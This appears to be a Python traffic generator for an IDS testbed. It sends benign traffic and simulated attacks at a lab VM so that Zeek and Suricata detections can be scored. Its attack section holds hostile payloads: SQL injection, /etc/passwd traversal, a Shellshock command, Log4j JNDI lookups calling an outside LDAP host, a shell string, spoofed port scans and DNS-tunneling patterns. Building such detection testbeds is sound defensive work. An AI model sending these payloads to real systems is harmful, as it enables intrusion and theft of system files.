#!/usr/bin/env python3
"""
Traffic Generation Engine for BTP Testbed.
Generates realistic non-loopback benign traffic and multi-protocol attack behaviors
(Zeek conn/http/dns/ssl and Suricata eve alert/http/dns/tls/payload_printable).

Run inside the Ubuntu VM with root privileges for raw Scapy packet operations:
    sudo python3 testbed/generate_traffic.py --target-ip 192.168.56.20 --interface ens33 --start-local-sink
"""

import argparse
import json
import os
import random
import socket
import struct
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import List, Optional, Tuple

import requests


def detect_default_non_loopback_ip() -> str:
    """Best-effort detection of the primary non-loopback interface IPv4 address."""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.connect(("8.8.8.8", 80))
        ip = sock.getsockname()[0]
        sock.close()
        if ip and not ip.startswith("127."):
            return ip
    except Exception:
        pass
    return "192.168.56.20"


def build_tls_client_hello(sni_hostname: str) -> bytes:
    """
    Construct a minimal RFC 5246 TLS 1.2 ClientHello packet with a Server Name
    Indication (SNI) extension so Zeek (`ssl.log`) and Suricata (`eve.tls.sni`)
    reliably extract `tls.sni` even against a basic TCP sink.
    """
    host_bytes = sni_hostname.encode("ascii", errors="ignore")
    # SNI extension (type 0x0000): ServerNameList -> host_type 0x00 -> len -> bytes
    sni_entry = b"\x00" + struct.pack("!H", len(host_bytes)) + host_bytes
    sni_list = struct.pack("!H", len(sni_entry)) + sni_entry
    sni_ext = struct.pack("!HH", 0x0000, len(sni_list)) + sni_list

    # Supported versions / EC point / basic cipher suites for realistic fingerprint
    client_random = os.urandom(32)
    session_id = b"\x00"  # 0-length session ID
    cipher_suites = struct.pack("!H", 4) + b"\xc0\x2f\x00\x9c"  # TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256, TLS_RSA_WITH_AES_128_GCM_SHA256
    compression = b"\x01\x00"  # null compression
    extensions = struct.pack("!H", len(sni_ext)) + sni_ext

    body = (
        b"\x03\x03"  # Client Version: TLS 1.2
        + client_random
        + session_id
        + cipher_suites
        + compression
        + extensions
    )
    handshake = b"\x01" + struct.pack("!I", len(body))[1:] + body  # HandshakeType ClientHello (1)
    record = b"\x16\x03\x01" + struct.pack("!H", len(handshake)) + handshake
    return record


def _start_local_sinks(bind_ip: str, http_port: int, https_port: int, dns_port: int) -> List[threading.Thread]:
    """Start lightweight HTTP, raw-TCP/TLS, and DNS UDP responders inside the VM."""

    class _MockHTTPHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"status":"ok","service":"btp-sink"}')

        def do_POST(self):
            length = int(self.headers.get("Content-Length", 0))
            if length > 0:
                _ = self.rfile.read(length)
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"status":"received"}')

        def log_message(self, format, *args):
            return

    threads: List[threading.Thread] = []

    try:
        http_srv = ThreadingHTTPServer((bind_ip, http_port), _MockHTTPHandler)
        t_http = threading.Thread(target=http_srv.serve_forever, daemon=True)
        t_http.start()
        threads.append(t_http)
        print(f"[*] Local HTTP sink listening on {bind_ip}:{http_port}")
    except Exception as e:
        print(f"[!] Could not bind HTTP sink on {bind_ip}:{http_port}: {e}")

    def _tls_sink():
        try:
            srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            srv.bind((bind_ip, https_port))
            srv.listen(32)
            while True:
                conn, _ = srv.accept()
                try:
                    _ = conn.recv(2048)
                    # Wait briefly so client closes cleanly (avoiding RST in Zeek conn.log)
                    conn.sendall(b"\x15\x03\x03\x00\x02\x02\x28")
                    conn.shutdown(socket.SHUT_WR)
                except Exception:
                    pass
                finally:
                    conn.close()
        except Exception as e:
            print(f"[!] Could not bind TLS sink on {bind_ip}:{https_port}: {e}")

    t_tls = threading.Thread(target=_tls_sink, daemon=True)
    t_tls.start()
    threads.append(t_tls)

    def _dns_sink():
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.bind((bind_ip, dns_port))
            while True:
                data, addr = sock.recvfrom(1024)
                if len(data) >= 12:
                    # Reflect minimal QR=1 NXDOMAIN-like header so Zeek logs DNS request+reply
                    tx_id = data[:2]
                    reply = tx_id + b"\x81\x80\x00\x01\x00\x00\x00\x00\x00\x00" + data[12:]
                    sock.sendto(reply, addr)
        except Exception as e:
            print(f"[!] Could not bind DNS sink on {bind_ip}:{dns_port}: {e}")

    t_dns = threading.Thread(target=_dns_sink, daemon=True)
    t_dns.start()
    threads.append(t_dns)
    time.sleep(0.3)
    return threads


def _send_tcp_tls_client_hello(target_ip: str, https_port: int, sni: str, dry_run: bool = False):
    payload = build_tls_client_hello(sni)
    if dry_run:
        return len(payload)
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(1.0)
    try:
        sock.connect((target_ip, https_port))
        sock.sendall(payload)
        try:
            sock.recv(512)
        except Exception:
            pass
    except Exception:
        pass
    finally:
        sock.close()
    return len(payload)


def _record_manifest(manifest: list, scenario: str, ground_truth: str, proto: str, src_ip: str, dst_ip: str, dst_port: int, detail: str):
    manifest.append({
        "ts": time.time(),
        "scenario": scenario,
        "ground_truth": ground_truth,
        "proto": proto,
        "src_ip": src_ip,
        "dst_ip": dst_ip,
        "dst_port": dst_port,
        "detail": detail,
    })


def generate_benign_traffic(
    target_ip: str,
    interface: Optional[str],
    http_port: int = 80,
    https_port: int = 443,
    dns_port: int = 53,
    iterations: int = 40,
    dry_run: bool = False,
    manifest: Optional[list] = None,
):
    """Generate realistic benign HTTP, DNS, and TLS SNI background traffic."""
    print(f"[*] Generating {iterations} rounds of benign non-loopback network traffic -> {target_ip}...")
    benign_domains = ["example.com", "wikipedia.org", "github.com", "ubuntu.com", "pypi.org", "cloudflare.com"]
    benign_sni = ["api.github.com", "cdn.cloudflare.net", "updates.ubuntu.com", "docs.python.org"]
    benign_paths = ["/", "/api/v1/health", "/assets/app.js", "/docs/getting-started", "/search?q=quarterly+ops"]
    benign_hosts = ["portal.corp.local", "docs.corp.local", "metrics.corp.local"]
    benign_uas = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0",
        "curl/8.5.0",
    ]

    scapy_mod = None
    if not dry_run:
        from scapy.all import IP, UDP, DNS, DNSQR, send
        scapy_mod = (IP, UDP, DNS, DNSQR, send)

    for i in range(iterations):
        domain = random.choice(benign_domains)
        if not dry_run and scapy_mod:
            IP, UDP, DNS, DNSQR, send = scapy_mod
            dns_pkt = IP(dst=target_ip) / UDP(dport=dns_port) / DNS(rd=1, qd=DNSQR(qname=domain))
            send(dns_pkt, iface=interface, verbose=False)
        if manifest is not None:
            _record_manifest(manifest, "benign_dns", "benign", "udp", "local", target_ip, dns_port, domain)

        host = random.choice(benign_hosts)
        path = random.choice(benign_paths)
        ua = random.choice(benign_uas)
        if not dry_run:
            try:
                requests.get(
                    f"http://{target_ip}:{http_port}{path}",
                    headers={"Host": host, "User-Agent": ua},
                    timeout=0.8,
                )
            except Exception:
                pass
        if manifest is not None:
            _record_manifest(manifest, "benign_http", "benign", "tcp", "local", target_ip, http_port, f"{host}{path}")

        sni = random.choice(benign_sni)
        _send_tcp_tls_client_hello(target_ip, https_port, sni, dry_run=dry_run)
        if manifest is not None:
            _record_manifest(manifest, "benign_tls", "benign", "tcp", "local", target_ip, https_port, sni)

        if not dry_run:
            time.sleep(0.05)

    print("[+] Benign traffic generation completed.")


def simulate_port_scan(
    target_ip: str,
    attacker_ip: Optional[str] = None,
    interface: Optional[str] = None,
    ports: Optional[List[int]] = None,
    rounds: int = 3,
    dry_run: bool = False,
    manifest: Optional[list] = None,
):
    """Simulate external TCP SYN & stealth XMAS port scans across sensitive service ports."""
    ports = ports or [21, 22, 23, 25, 80, 443, 445, 3306, 3389, 8080, 8443]
    print(f"[*] Simulating SYN/XMAS port scans ({rounds} rounds) on {target_ip}...")
    if not dry_run:
        from scapy.all import IP, TCP, send

    for r in range(rounds):
        for port in ports:
            flags = "S" if r % 2 == 0 else "FPU"  # Alternate SYN scan and XMAS stealth scan
            if not dry_run:
                ip_layer = IP(src=attacker_ip, dst=target_ip) if attacker_ip else IP(dst=target_ip)
                pkt = ip_layer / TCP(sport=random.randint(32000, 61000), dport=port, flags=flags)
                send(pkt, iface=interface, verbose=False)
                time.sleep(0.02)
            if manifest is not None:
                _record_manifest(manifest, f"port_scan_{flags}", "malicious", "tcp", attacker_ip or "local", target_ip, port, f"flags={flags}")
    print("[+] Port scan simulation completed.")


def simulate_http_attacks(
    target_ip: str,
    http_port: int = 80,
    rounds: int = 5,
    dry_run: bool = False,
    manifest: Optional[list] = None,
):
    """Simulate SQLi, path traversal, shell command injection, and Suricata ET-triggering HTTP payloads."""
    target_url = f"http://{target_ip}:{http_port}"
    print(f"[*] Simulating HTTP & Suricata alert-triggering exploits ({rounds} rounds) on {target_url}...")
    attack_payloads = [
        ("GET", "/login.php?user=admin%27%20OR%201=1--", {"User-Agent": "sqlmap/1.7.2#stable"}, None, "http_sqli"),
        ("GET", "/../../../../etc/passwd", {"User-Agent": "Nikto/2.1.6"}, None, "http_traversal"),
        ("GET", "/cgi-bin/test.cgi?cmd=;id", {"User-Agent": "() { :; }; /bin/bash -c 'cat /etc/passwd'"}, None, "http_shellshock"),
        ("GET", "/search?q=${jndi:ldap://185.220.101.5:1389/Exploit}", {"User-Agent": "${jndi:ldap://185.220.101.5:1389/a}"}, None, "http_log4j_jndi"),
        ("POST", "/api/v1/exec", {"User-Agent": "Mozilla/5.0 Nmap Scripting Engine"}, "cmd=uid=0(root) gid=0(root) groups=0(root); /bin/sh -i", "http_payload_rce"),
    ]
    for _ in range(rounds):
        for method, path, headers, body, scenario in attack_payloads:
            hdrs = {"Host": "app-target.corp.local", **headers}
            if not dry_run:
                try:
                    if method == "GET":
                        requests.get(f"{target_url}{path}", headers=hdrs, timeout=1.0)
                    else:
                        requests.post(f"{target_url}{path}", headers=hdrs, data=body, timeout=1.0)
                except Exception:
                    pass
                time.sleep(0.05)
            if manifest is not None:
                _record_manifest(manifest, scenario, "malicious", "tcp", "local", target_ip, http_port, path)
    print("[+] HTTP attack simulation completed.")


def simulate_dns_tunneling(
    target_ip: str,
    attacker_ip: Optional[str] = None,
    interface: Optional[str] = None,
    dns_port: int = 53,
    count: int = 12,
    dry_run: bool = False,
    manifest: Optional[list] = None,
):
    """Simulate DNS tunneling & DGA/C2 exfiltration query patterns."""
    print(f"[*] Simulating {count} DNS tunneling / C2 queries -> {target_ip}:{dns_port}...")
    if not dry_run:
        from scapy.all import IP, UDP, DNS, DNSQR, send

    for i in range(count):
        random_sub = f"{random.getrandbits(48):012x}"
        suffix = "exfil-c2.test" if i % 2 == 0 else "c2-beacon.corp.badactor"
        qname = f"{random_sub}.{suffix}"
        qtype = "TXT" if i % 2 == 0 else "A"
        if not dry_run:
            ip_layer = IP(src=attacker_ip, dst=target_ip) if attacker_ip else IP(dst=target_ip)
            pkt = ip_layer / UDP(dport=dns_port) / DNS(rd=1, qd=DNSQR(qname=qname, qtype=qtype))
            send(pkt, iface=interface, verbose=False)
            time.sleep(0.05)
        if manifest is not None:
            _record_manifest(manifest, "dns_exfil_c2", "malicious", "udp", attacker_ip or "local", target_ip, dns_port, qname)
    print("[+] DNS tunneling simulation completed.")


def simulate_tls_attacks(
    target_ip: str,
    https_port: int = 443,
    count: int = 10,
    dry_run: bool = False,
    manifest: Optional[list] = None,
):
    """Simulate TLS C2/DGA handshakes so Zeek `ssl.log` and Suricata `tls.sni` capture malicious SNIs."""
    print(f"[*] Simulating {count} TLS C2/DGA SNI handshakes -> {target_ip}:{https_port}...")
    c2_snis = [
        "c2-beacon-node42.duckdns.org",
        "stage2.exfil-gateway.top",
        "x8f3a9c12.dga-sync.biz",
        "cobalt-stager.badactor.net",
        "cdn-telemetry-c2.dyndns.org",
    ]
    for i in range(count):
        sni = c2_snis[i % len(c2_snis)]
        _send_tcp_tls_client_hello(target_ip, https_port, sni, dry_run=dry_run)
        if manifest is not None:
            _record_manifest(manifest, "tls_c2_sni", "malicious", "tcp", "local", target_ip, https_port, sni)
        if not dry_run:
            time.sleep(0.05)
    print("[+] TLS C2 SNI simulation completed.")


def parse_args(argv: Optional[List[str]] = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Generate parameterized non-loopback Zeek/Suricata testbed traffic.")
    parser.add_argument("--target-ip", type=str, default=None,
                        help="Destination IP (default: auto-detected non-loopback host IP)")
    parser.add_argument("--attacker-ip", type=str, default=None,
                        help="Optional source IP spoofing for Scapy packets (e.g. 185.220.101.5)")
    parser.add_argument("--interface", type=str, default=None,
                        help="Network interface name for Scapy send (e.g. eth0, ens33)")
    parser.add_argument("--http-port", type=int, default=80, help="HTTP target port (default: 80)")
    parser.add_argument("--https-port", type=int, default=443, help="TLS target port (default: 443)")
    parser.add_argument("--dns-port", type=int, default=53, help="DNS target port (default: 53)")
    parser.add_argument("--benign-count", type=int, default=40, help="Number of benign multi-protocol rounds (default: 40)")
    parser.add_argument("--malicious-rounds", type=int, default=4, help="Multi-protocol attack scale factor (default: 4)")
    parser.add_argument("--start-local-sink", action="store_true",
                        help="Run lightweight HTTP/TLS/DNS listeners so L7 handshakes complete cleanly")
    parser.add_argument("--sink-only", action="store_true",
                        help="Only run HTTP/TLS/DNS listeners on --bind-ip (pair with netns veth client)")
    parser.add_argument("--bind-ip", type=str, default="0.0.0.0",
                        help="Local IP address for --start-local-sink / --sink-only (default: 0.0.0.0)")
    parser.add_argument("--allow-loopback", action="store_true",
                        help="Allow 127.0.0.1 target IP explicitly (not recommended)")
    parser.add_argument("--dry-run", action="store_true",
                        help="Construct payloads/manifest without transmitting packets on the wire")
    parser.add_argument("--manifest-out", type=str, default=os.path.expanduser("~/btp_traffic_manifest.jsonl"),
                        help="Path to write JSONL scenario ground-truth manifest")
    return parser.parse_args(argv)


def main(argv: Optional[List[str]] = None):
    args = parse_args(argv)
    if args.sink_only:
        print(f"=== Starting BTP Sink Only on {args.bind_ip} (HTTP:{args.http_port}, TLS:{args.https_port}, DNS:{args.dns_port}) ===")
        _start_local_sinks(args.bind_ip, args.http_port, args.https_port, args.dns_port)
        try:
            while True:
                time.sleep(1.0)
        except KeyboardInterrupt:
            print("\n[*] Sink shutting down.")
        return

    target_ip = args.target_ip or detect_default_non_loopback_ip()
    if target_ip.startswith("127.") and not args.allow_loopback:
        raise SystemExit(
            f"[!] Refusing loopback target IP '{target_ip}' (causes false-negative confounds). "
            f"Pass your VM interface IP via --target-ip or pass --allow-loopback explicitly."
        )

    print("=== Starting Parameterized Non-Loopback Testbed Simulation ===")
    print(f"    Target={target_ip} | Interface={args.interface or 'auto'} | AttackerSrc={args.attacker_ip or 'interface'} | DryRun={args.dry_run}")

    if args.start_local_sink and not args.dry_run:
        _start_local_sinks(args.bind_ip, args.http_port, args.https_port, args.dns_port)

    manifest: list = []
    generate_benign_traffic(
        target_ip=target_ip,
        interface=args.interface,
        http_port=args.http_port,
        https_port=args.https_port,
        dns_port=args.dns_port,
        iterations=args.benign_count,
        dry_run=args.dry_run,
        manifest=manifest,
    )
    simulate_port_scan(
        target_ip=target_ip,
        attacker_ip=args.attacker_ip,
        interface=args.interface,
        rounds=max(2, args.malicious_rounds),
        dry_run=args.dry_run,
        manifest=manifest,
    )
    simulate_http_attacks(
        target_ip=target_ip,
        http_port=args.http_port,
        rounds=max(2, args.malicious_rounds),
        dry_run=args.dry_run,
        manifest=manifest,
    )
    simulate_dns_tunneling(
        target_ip=target_ip,
        attacker_ip=args.attacker_ip,
        interface=args.interface,
        dns_port=args.dns_port,
        count=max(8, args.malicious_rounds * 3),
        dry_run=args.dry_run,
        manifest=manifest,
    )
    simulate_tls_attacks(
        target_ip=target_ip,
        https_port=args.https_port,
        count=max(6, args.malicious_rounds * 2),
        dry_run=args.dry_run,
        manifest=manifest,
    )

    if args.manifest_out:
        os.makedirs(os.path.dirname(os.path.abspath(args.manifest_out)), exist_ok=True)
        with open(args.manifest_out, "w", encoding="utf-8") as f:
            for item in manifest:
                f.write(json.dumps(item) + "\n")
        print(f"[+] Wrote {len(manifest)} flow scenario entries to {args.manifest_out}")

    print("=== Traffic Simulation Finished ===")


if __name__ == "__main__":
    main()
